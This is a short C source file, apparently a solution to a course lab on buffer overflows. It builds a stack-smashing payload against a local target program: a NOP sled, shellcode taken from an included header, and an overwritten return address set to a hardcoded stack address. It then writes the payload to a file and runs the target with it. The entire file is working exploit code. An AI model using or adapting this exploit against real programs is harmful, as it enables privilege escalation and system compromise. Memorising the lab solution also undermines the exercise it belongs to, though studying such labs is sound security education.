#include <string.h>
#include <unistd.h>
#include "shellcode.h"
#include "write_xploit.h"

#define TARGET "/tmp/target2"
#define DEFAULT_OUTPUT "/tmp/xploit2_output"

int main(int argc, char *argv[])
{
  // TODO determine size of exploit
  char exploit[520];

  // TODO fill exploit buffer
  memset(exploit, 0x90, sizeof(exploit)); // NOP sled

  int shellcode_offset = 100;
  memcpy(exploit + shellcode_offset, shellcode, sizeof(shellcode)-1); // -1 is to prevent copying null terminator

  int64_t ret = 0x7fffffffe200;
  memcpy(exploit + 128, &ret, 8);

  // Write the exploit buffer to a file
  write_xploit(exploit, sizeof(exploit), DEFAULT_OUTPUT);

  char *args[] = { TARGET, DEFAULT_OUTPUT, NULL };
  char *env[] = { NULL };
  execve(TARGET, args, env);
  perror("execve failed");
  fprintf(stderr, "try running \"sudo make install\" in the targets directory\n");

  return 0;
}